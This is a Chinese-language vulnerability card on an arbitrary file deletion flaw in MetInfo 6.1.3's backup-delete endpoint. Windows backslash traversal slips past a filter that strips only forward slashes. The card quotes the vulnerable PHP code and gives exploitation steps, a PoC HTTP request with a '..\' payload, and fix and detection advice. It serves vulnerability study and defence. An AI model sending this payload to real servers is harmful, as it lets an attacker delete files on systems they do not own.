---
id: web-php-metinfo-dodelete-zip-backslash-unlink-traversal
title: MetInfo 6.1.3 后台备份恢复 dodelete_zip 任意文件删除：str_replace('/', '') 只滤正斜杠，Windows ..\ 反斜杠穿越 unlink
type: scenario
domain: web
path: web/php
technique: metinfo-dodelete-zip-str-replace-backslash-unlink-traversal
tags:
- php
- metinfo
- cms
- arbitrary-file-delete
- path-traversal
- unlink
- windows
- backslash
- admin
cve: []
severity: medium
confidence: high
affected_versions: 6.1.3
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1342
  verified_at: '2026-12-17T03:07:33+08:00'
  notes: 已对照原文与图 01/02/03 核对：dodelete_zip 源码（str_replace("/", ""), $type 默认 web, file_exists + @unlink, response physicaldelok）、POST a=dodelete_zip&file=..\sql\<name>.zip 请求、string(72) 实际路径与 {"status":1,"data":"删除成功"} 响应均与原文/截图一致；affected_versions 6.1.3 依据截图（MetInfo 版权头、后台备份版本列 6.1.3、站点根 6.1.3版功能及说明.txt，原文称审计对象为最新版且漏洞存在）保留；未在本机复跑
url: /docs/web/php/web-php-metinfo-dodelete-zip-backslash-unlink-traversal/
draft: false
kb_aliases:
- MetInfo 任意文件删除
- dodelete_zip 路径穿越
- databack 删除备份 zip
- str_replace 正斜杠过滤绕过
- Windows 反斜杠 unlink
---

## 一句话结论

MetInfo 后台「数据库备份恢复」的 `dodelete_zip()` 把请求参数 `$_M['form']['file']` 仅做 `str_replace('/', '', ...)` 后拼进 `PATH_WEB_ADMIN_FILE.'/databack/'.$type.'/'.$file`，再 `file_exists()` + `@unlink()`；过滤没管 `..` 与 Windows 反斜杠，后台请求 `a=dodelete_zip&file=..\sql\<name>.zip` 即可穿越出 `databack/web/` 删除服务器上任意可写文件（原文删除 `databack/sql/` 下的备份 zip 并返回“删除成功”）。

## 原理

- 代码位于 `app/system/databack/admin/index.class.php` 的 `dodelete_zip()`（原文约 821–836 行）：

```php
public function dodelete_zip()
{
    global $_M;
    $file = str_replace('/', '', $_M['form']['file']);
    $type = $_M['form']['type'] == 'upload' ? 'upload' : 'web';
    $zipname = PATH_WEB_ADMIN_FILE.'/databack/'.$type.'/'.$file;
    if(file_exists($zipname)){
        @unlink($zipname);
        response($_M['word']['physicaldelok'],1);
    }
    response($_M['word']['setdbNotExist']);
}
```

- **过滤不完整**：只删正斜杠 `/`，`..` 和 `\` 完整保留；Windows 上 `\` 与 `/` 都是目录分隔符。`type` 省略时取 `web`，`databack/web/..\sql\<file>` 被文件系统解析成 `databack/sql/<file>`，即上跳出一层；多加 `..\` 可继续越出备份目录。
- **需要文件存在**：`file_exists($zipname)` 通过才 `unlink`，所以只能删实际存在的文件；但可删除站点内任意 Web 进程有权限删除的文件（备份 zip、配置、安装锁、日志等）。
- **参数来源**：`$_M['form']` 由公共初始化从 `$_GET/$_POST/$_COOKIE` 导入（`foreach(... ) $_M['form'][$_key]=...`），`file`、`type` 直接由请求控制。
- **权限面**：功能在后台 databack 模块内，需管理员会话（原文先通过存储型 XSS 盗取管理员 cookie）。

## 触发条件

- 已有后台管理员会话（或劫持到的管理员 cookie），可访问 `/admin/index.php?...&n=databack&c=index&a=dodelete_zip`。
- Web 运行在 Windows（`..\` 反斜杠生效）；Linux 下 `/` 被 `str_replace` 删除且 `\` 不是分隔符，本 payload 不成立。
- 目标文件存在且 Web 进程有删除权限；路径相对 `databack/<type>/` 用 `..\` 调整层级。

## 利用步骤

1. 登录后台（或使用窃取的管理员 cookie），抓取备份列表/删除备份 zip 的请求。
2. 构造 `POST/GET /admin/index.php?lang=cn&anyid=&n=databack&c=index&a=dodelete_zip&file=..\sql\<目标文件>`（不传 `type` 默认为 `web`）。
3. 观察响应：`string(…) "…/admin/databack/web/..\sql\<目标文件>"` 与 `{"status":1,"data":"删除成功"}`。
4. 验证目标文件已删除；删除其它目录文件时按 `databack/web/` 到目标的深度调整 `..\` 层数。

## PoC

```http
POST /admin/index.php?lang=cn&anyid=&n=databack&c=index&a=dodelete_zip&file=..\sql\<name>.zip HTTP/1.1
Host: <target>
Cookie: <admin session>
Content-Length: 0
```

```text
string(72) "D:\...\WWW\<admin>\admin/databack/web/..\sql\<name>.zip"
{"status":1,"data":"删除成功"}
```

说明：原文目标文件名打码；PoC 未在本机复跑。

## 变体与关联

- 同模式不同应用：[[web-php-ibos-database-restore-key-unlink-traversal]]（IBOS 数据库恢复 `key[]` 仅 `str_replace('/','')` 后 `unlink`，同样 Windows 反斜杠穿越删除）；[[web-php-backslash-dotdot-component-whitelist-arbitrary-read]]（同过滤缺陷但 sink 为任意文件读取）；同 CMS 其它卡 [[web-php-rce-metinfo-ob-destruct-controlled-echo-file-write-webshell]]、[[web-generic-file-upload-metinfo-databack-zip-validation-dounzip-traversal]]。
- 变体：传 `type=upload` 时基目录变为 `databack/upload/`，穿越层数相应变化；多级 `..\..\` 可删除站点其它目录文件。
- 边界：Linux 下不成立；`realpath()` 规范化后做前缀校验、拒绝 `..` 与 `\`、或仅允许备份文件名白名单时失效。

## 检测与防御

- **修复**：`file` 只允许备份文件名白名单（`^[0-9A-Za-z_.-]+$` 且禁止 `..`），`type` 限定 `web|upload`；删除前 `realpath()` 确认目标在 `databack/<type>/` 内。
- **检测**：`dodelete_zip` 请求的 `file` 参数出现 `..`、`\`、`%5c`；后台对备份目录之外文件的删除事件；文件完整性监控。
- **加固**：Web 进程最小权限；后台入口限制来源并强口令/二次认证。
